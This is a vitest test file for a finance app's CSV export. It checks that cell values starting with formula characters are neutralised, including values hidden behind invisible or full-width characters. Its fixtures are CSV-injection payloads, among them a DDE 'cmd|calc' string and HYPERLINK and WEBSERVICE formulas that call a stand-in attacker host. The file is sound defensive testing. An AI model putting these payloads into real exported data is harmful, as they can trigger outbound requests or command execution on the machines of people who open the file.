import { jsonToCSV } from 'react-papaparse';
import { describe, expect, it } from 'vitest';
import { financeRowsToCsv } from './export-csv';

function cells(csv: string) {
  const [header, ...rows] = csv.split('\r\n');
  return { header, rows };
}

describe('financeRowsToCsv', () => {
  it.each([
    '=HYPERLINK("https://attacker.example","Refund")',
    '+1+cmd|calc',
    '-2+3',
    '@SUM(A1:A9)',
    '\t=1+1',
  ])('neutralizes formula-leading description %j', (description) => {
    const { rows } = cells(financeRowsToCsv([{ description }]));
    const quoted = `"'${description.replaceAll('"', '""')}"`;
    expect(rows[0]).toBe(quoted);
  });

  it.each([' =1+1', '\u00a0+1', '\ufeff@SUM(A1)', '\n-2+3', '\uff1dcmd'])(
    'neutralizes a formula behind leading invisible text or in full width %j',
    (description) => {
      const { rows } = cells(financeRowsToCsv([{ description, amount: -1 }]));
      expect(rows[0]).toBe(`"'${description}",-1`);
    }
  );

  it('neutralizes a formula that continues onto another line', () => {
    const csv = financeRowsToCsv([
      { description: '=WEBSERVICE("https://attacker.example")\nlunch' },
    ]);
    expect(csv).toContain(`"'=WEBSERVICE`);
  });

  it('keeps negative numeric amounts numeric and plain text untouched', () => {
    const csv = financeRowsToCsv([
      {
        amount: -50_000,
        description: 'Cơm trưa - team',
        wallet: 'Cash',
        tags: null,
      },
      { amount: 1_234.56, description: 'Salary', wallet: 'Bank', tags: 'a' },
    ]);
    expect(cells(csv)).toEqual({
      header: 'amount,description,wallet,tags',
      rows: ['-50000,Cơm trưa - team,Cash,', '1234.56,Salary,Bank,a'],
    });
  });

  it('matches papaparse output for rows without formulas', () => {
    const rows = [
      {
        amount: -1.5,
        description: 'a, "quoted"\nnote',
        when: new Date('2026-04-10T10:00:00.000Z'),
        flag: true,
        empty: undefined,
        padded: ' edge ',
      },
      { amount: 0, description: 'Cơm', when: null, flag: false, padded: 'x' },
    ];

    expect(financeRowsToCsv(rows)).toBe(jsonToCSV(rows));
    expect(financeRowsToCsv([])).toBe(jsonToCSV([]));
  });
});
